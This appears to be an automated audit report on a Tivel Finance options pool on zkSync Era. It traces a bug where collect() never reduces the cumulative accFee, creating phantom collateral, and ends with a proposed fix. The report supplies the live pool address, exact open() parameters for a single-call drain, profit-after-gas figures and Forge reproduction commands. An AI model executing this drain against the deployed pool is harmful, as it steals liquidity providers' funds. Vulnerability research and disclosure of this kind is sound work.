# Tivel Finance — legacy Pool `open()` free-collateral drain (cumulative `accFee` double-count)

- **Protocol:** Tivel Finance (DefiLlama `Options Vault`; track `basis-options`; queue rank 1312; wave 27 agent 6)
- **Chains:** zkSync Era (chainId 324) and Scroll (534352) audited; **primary exploit chain:** zkSync Era
- **Pinned block (exploit / PoC):** zkSync Era **73,500,000** (latest 73,502,311; gasPrice 45,250,000 wei = 0.04525 gwei; ETH ≈ $1,532.18)
- **Secondary pinned block:** Scroll **37,126,601**
- **Verdict:** **EXTRACTABLE — HIGH**
- **No EX number assigned** (parent assigns campaign EX IDs from EX-01)
- **PoC:** `research/campaigns/remaining-defi-categories/waves/wave_27/work/tivel-finance/fuzz/test/TivelExploit.t.sol`
- **Logs:** `work/tivel-finance/evidence/forge_test.log`, `forge_fuzz.log`, `state_snapshot.json`
- **Address set:** `addresses/tivel-finance.json` (72 rows)

## Why this is in scope (full discovery / lineage sweep)

DefiLlama's Tivel adapter (`projects/tivel-finance/index.js`) reads only **one factory per chain**:
`0xf7c504346b27F6073F7182e61f870531Fca1c09d` (zkSync Era, 4 pools) and
`0x30e44f48c9542533cB0b6b7dA39F6d42F26D843f` (Scroll, 4 pools). Listed TVL is only ~$0.395.

The mandatory lineage sweep from deployer **`0xE1b4Ce68ef1d78E95F543bD1F0a42Fe48e66692A`** (also
`manager()` of every factory) found **11 Tivel factories / 37 pools**:

| Chain | Factories (creation block) | Pools | Value (quote balances) |
|---|---|---:|---|
| zkSync Era | `0x1A18c4Fb…` (31,119,763), `0x13065111…` (31,707,884), `0x6140F5E1…` (31,718,507), `0xe17AEecD…` (34,956,504), `0x6160761A…` (36,212,796), `0x387F289C…` (36,462,582), `0x846FcA82…` (36,545,329), `0x37E38bd7…` (42,384,488), `0xf7c50434…` (42,396,251) | 32 | **31.61 USDC + ~0.001805 WETH + 0.089727 USDT** (legacy families hold 31.60926 USDC + ~0.001705 WETH, omitted by DefiLlama) |
| Scroll | `0x2A15cb76…` (7,544,726, 1 pool, empty), `0x30e44f48…` (7,547,478, 4 pools) | 5 | 83 raw USDC + 100,037,570,049,812 wei WETH + 0 (matches DefiLlama ~$0.15–0.24) |

- zkSync Era deployer sweep: **218 direct creations** = **153 runtime codehash clusters** (18+ additional factory pools are created by `PoolDeployer` CREATE2 and were enumerated via `factory.pools(i)`); Scroll deployer sweep: **58 creations** = **50 clusters** (all 5 Scroll pools share runtime hash `0x6349d9fd…`, 19,903 B).
- 15 additional reward-farm/staking peripherals (8 zk, 7 Scroll, unverified; owner `0xE1b4…`, `positionManager()` = Tivel NPM, `poolLength()=1`) hold only **0.00105 WETH + 0.1 USDC** dust; checked, no unprivileged drain found, excluded from TVL/value claims.
- The vulnerable pool is **`0x761b63F5800B2C1254021E99F3d0193710430048`** of legacy verified Factory **`0x846FcA826196B3D674fd1691Bb785F3E4216BC0F`**. Both Factory and Pool are verified on the zkSync Era explorer (`contracts/Pool.sol:Pool`, solc 0.8.15, 46,891-byte verified source; saved at `work/tivel-finance/src/Pool_0x761b_verified.sol`).

## Root cause

`Pool.collect()` (**`contracts/Pool.sol:280–308`**) pays fees and decrements the per-LP
`pos.pendingFee` but **never decrements the public cumulative `accFee`**:

```solidity
// Pool.sol:298-304 (verified source)
if (_amount > pos.pendingFee || _amount > accFee) revert InsufficientOutput();
pos.pendingFee -= _amount;
TransferHelper.safeTransfer(quoteToken, _to, _amount); // accFee NOT reduced
```

`Pool._checkInputTokens()` (**`Pool.sol:393–425`**) then treats the full
cumulative `accFee` as if it were still held in the pool's quote balance:

```solidity
uint256 collateralAmount = IERC20(_params.collateral).balanceOf(address(this));
collateralAmount -= (collateralReserve[_params.collateral] + baseReserve[_params.collateral]);
if (_params.collateral == _params.quoteToken) {
    collateralAmount -= (quoteReserve - quoteInDebt - accFee - accProtocolFee);
}
if (collateralAmount < _params.collateralAmount) return false;
```

Because `accFee` is a lifetime accumulator while the actual balance only contains uncollected
fees, subtracting `accFee` understates required quote reserves and creates **free collateral**:

```
free collateral = balance - collateralReserve - baseReserve
                  - (quoteReserve - quoteInDebt - accFee - accProtocolFee)
```

For pool `0x761b63F5…` at block 73,500,000:

| Variable | Value (raw USDC, 6 dec) |
|---|---:|
| `quoteToken` | USDC `0x3355df6D…` |
| `quoteReserve` | 1,000,000 (1.000000 USDC) |
| `quoteInDebt` | 0 |
| `withdrawingLiquidity` | 0 |
| `accFee` | 913,897 (cumulative; not decremented by `collect`) |
| `accProtocolFee` | 0 |
| `collateralReserve[USDC]` / `baseReserve[USDC]` | 0 / 0 |
| actual USDC balance | 1,001,897 |
| `quoteReserve - quoteInDebt - accFee` | 86,103 |
| **free collateral** | **1,001,897 − 86,103 = 915,794 raw USDC (0.915794 USDC)** |

`Pool.open()` (**`Pool.sol:428`**) is `external ... lock` and has **no caller restriction, no router
requirement, no signature and no owner check**. It uses
`_previewTradePosition` for validation (WETH/USDC price from PriceFeed; baseAmount=1 wei yields
baseValue 0; quote collateral LT/LTV checks pass) and transfers
`realQuoteAmount = quoteAmount - fee` to caller-chosen `owner`. With `deadline = block.timestamp + 10`
the fee rounds to **0**. `availableLiquidity = 1,000,000 >= 915,794`, so the transfer succeeds.

## Exploit path (single transaction, called directly on Pool, no Router)

1. At zkSync Era block 73,500,000, attacker `0x…BEEF` obtains 1 wei WETH (`WETH.deposit{value:1}()`)
   and transfers 1 wei WETH to Pool `0x761b63F5…` (so `_checkInputTokens` sees `baseAmount >= 1`;
   the pool has `baseReserve[WETH]=0` and WETH balance 0).
2. Attacker calls `Pool(0x761b63F5…).open` with:
   ```solidity
   OpenTradePositionParams({
       owner: attacker,
       baseToken: WETH,                    // 0x5AEa5775…
       quoteToken: USDC,                   // 0x3355df6D…
       collateral: USDC,
       baseAmount: 1,                      // 1 wei WETH
       quoteAmount: 915794,                // 0.915794 USDC
       collateralAmount: 915794,           // phantom collateral from accFee double-count
       deadline: block.timestamp + 10,     // fee = 0
       stoplossPrice: 0,
       takeProfitPrice: 0
   })
   ```
3. `_checkInputTokens` accepts `collateralAmount=915,794` because its computed free collateral
   is exactly 915,794; preview returns valid; `_availableLiquidity()` = 1,000,000 ≥ 915,794.
4. `Pool.open` records `quoteInDebt += 915,794`, `collateralReserve[USDC] += 915,794` (no tokens
   were actually deposited), calls `_addFee` (fee 0), and transfers **915,794 raw USDC** to
   attacker (`realQuoteAmount = 915,794`).
5. The attacker leaves the position open; it is unbacked beyond the pool's own double-counted
   accounting. The pool's USDC balance falls to **86,103**, while `quoteReserve` remains
   **1,000,000** — LPs are short **915,794 raw USDC**.

## Before / after state (deployed verified Pool, fork block 73,500,000)

| State | Before | After |
|---|---:|---:|
| Pool `0x761b…` USDC balance | 1,001,897 | **86,103** |
| Attacker USDC balance | 0 | **915,794** |
| Pool `quoteInDebt` | 0 | 915,794 |
| Pool `collateralReserve[USDC]` | 0 | 915,794 |
| Pool `quoteReserve` | 1,000,000 | 1,000,000 |
| Position created | — | `positionKey 46329665573444997957431180978147700559470305310805580343660914150628112386966` |

## Economics (net positive after gas)

- Gross extraction: **0.915794 USDC** (915,794 raw; USDC ≈ $1.00).
- Precondition cost: 1 wei WETH (~$0) + 1 wei WETH transfer gas.
- Gas on zkSync Era: gasPrice **45,250,000 wei** (0.04525 gwei); comparable `open`-class transactions
  observed on the same explorer use **324,303–698,202 gas**. Even budgeting **1,000,000 gas**:
  `1,000,000 × 45,250,000 wei = 0.00004525 ETH ≈ $0.069` at ETH $1,532.18 (at 698,202 gas ≈ $0.048).
- **Net ≈ $0.85–$0.87 per call** (gross $0.9158 − gas $0.048–0.069). No flash loan, no oracle,
  no capital beyond 1 wei WETH, no multi-block wait.
- Cap: free collateral is capped by `collateralAmount` comparison (915,794); after this open,
  `quoteInDebt` rises and subsequent `quoteReserve - quoteInDebt - accFee - accProtocolFee`
  underflows (`accFee` still 913,897) so the same pool cannot be recycled.

## Reproduction

```bash
cd research/campaigns/remaining-defi-categories/waves/wave_27/work/tivel-finance/fuzz
/tmp/fz/forge test --zksync --match-test "test_exploit_drain_free_collateral|test_control_no_free_collateral_reverts" -vv
# PASS: test_exploit_drain_free_collateral -> poolBefore 1001897, poolAfter 86103,
#       attacker USDC 0 -> 915794
# PASS: test_control_no_free_collateral_reverts -> newer pool 0x686F… reverts
/tmp/fz/forge test --zksync --match-test testFuzz_open_any_amount_drains --fuzz-runs 10
# PASS 10/10 (amounts 1..915794; gain == pool loss)
```

Fuzz note (honest limit): 10 fuzz runs were executed because each zkSync Era fork `setUp`/run cost
~6 s on the shared box (60.5 s for 10 runs). Deterministic state/exploit/control tests were run
against the deployed bytecode at pinned block 73,500,000; the full 1,000-run target is not claimed.

## Supporting checks / secondary pools

- **Control (no phantom collateral):** newer factory pool `0x686FB54B…` has `accFee=0`, free
  collateral 0; direct zero-deposit `open` with quoteAmount 89,727 reverts. This proves the
  exploit is specific to the cumulative-`accFee` accounting gap, not a generic fork artifact.
- **Legacy pool `0xa5d753…` (Factory `0x6160…`):** free collateral 18,172 raw USDC (0.018172 USDC)
  but gas ~$0.02 makes it marginal/negative; not relied on.
- **Legacy pool `0xad520…` (Factory `0x6140…`):** free WETH 403,588,610,827,713 wei
  (≈$0.61) but `availableLiquidity` is only 10,273,747,660,754 wei (~$0.016), so a direct open
  is capped below gas; 19 open legacy positions (posLen 19) exist but close routes pay position
  owners via `Monitor`/`PositionStorage` and `liquidationFeeRate=0`, so not an unprivileged profit.
- **Scroll current factory pool `0x787d…`:** same bug gives free 75,140,099,624 wei WETH
  (~$0.0001) after clearing stale `withdrawingLiquidity`; non-economic.
- Other legacy pools with free quote: 1,269 / 321 / 1,910 / 7,087 raw USDC and 150,864,454,659 /
  344,792,723,659 wei WETH — all dust relative to gas; collected in `state_snapshot.json`.

## Risks / mitigations / gate

- **No privilege gate on the exploit:** any external address can call `Pool.open` directly.
  Manager EOA `0xE1b4…` controls factory configs (privileged, not used); factories have no proxy.
- **Pre-existing state:** exploit requires the pinned state at block 73,500,000 (USDC balance
  1,001,897, accFee 913,897). If LP fees were collected/moved or pool drained first, free collateral
  changes; at pin the listed values are exact and confirmed by fork test.
- **Dead chain / other chains:** no unreadable chain; both zkSync Era and Scroll verified.
- **Suggested fix (for report):** decrement `accFee` in `Pool.collect()` (and/or track actual
  uncollected fees separately from lifetime fees) and/or compute free collateral as
  `balance - collateralReserve - baseReserve - (quoteReserve - quoteInDebt)` with a separate
  fee-claim accounting; also enforce `msg.sender == router`/`owner == msg.sender` on direct
  `Pool.open` if intended to be router-only.

## Falsifier

At zkSync Era block ≥ 73,500,000, any of the following overturns this EXTRACTABLE verdict:
1. `Pool(0x761b…).open` reverts for `(owner=attacker, WETH, USDC, USDC, baseAmount=1,
   quoteAmount=915,794, collateralAmount=915,794, deadline=now+10, 0, 0)` after 1 wei WETH transfer;
2. Pool `0x761b…` USDC balance < 915,794 or `quoteReserve - quoteInDebt - accFee - accProtocolFee`
   no longer gives ≥ 915,794 free collateral (e.g., accFee decremented/zeroed);
3. 0x761b is not a Tivel-family deployment of deployer `0xE1b4…`/Factory `0x846FcA82…`;
4. gas cost at the pinned state exceeds gross 0.915794 USDC (~13.3M gas at 45.25 gwei, ETH $1,532);
5. any change requiring Router/operator/owner for direct `Pool.open`.

## Files

- `research/campaigns/remaining-defi-categories/waves/wave_27/work/tivel-finance/fuzz/test/TivelExploit.t.sol`
- `research/campaigns/remaining-defi-categories/waves/wave_27/work/tivel-finance/evidence/forge_test.log`
- `research/campaigns/remaining-defi-categories/waves/wave_27/work/tivel-finance/evidence/forge_fuzz.log`
- `research/campaigns/remaining-defi-categories/waves/wave_27/work/tivel-finance/evidence/state_snapshot.json`
- `research/campaigns/remaining-defi-categories/addresses/tivel-finance.json`
- `research/campaigns/remaining-defi-categories/waves/wave_27/results/tivel-finance.json`
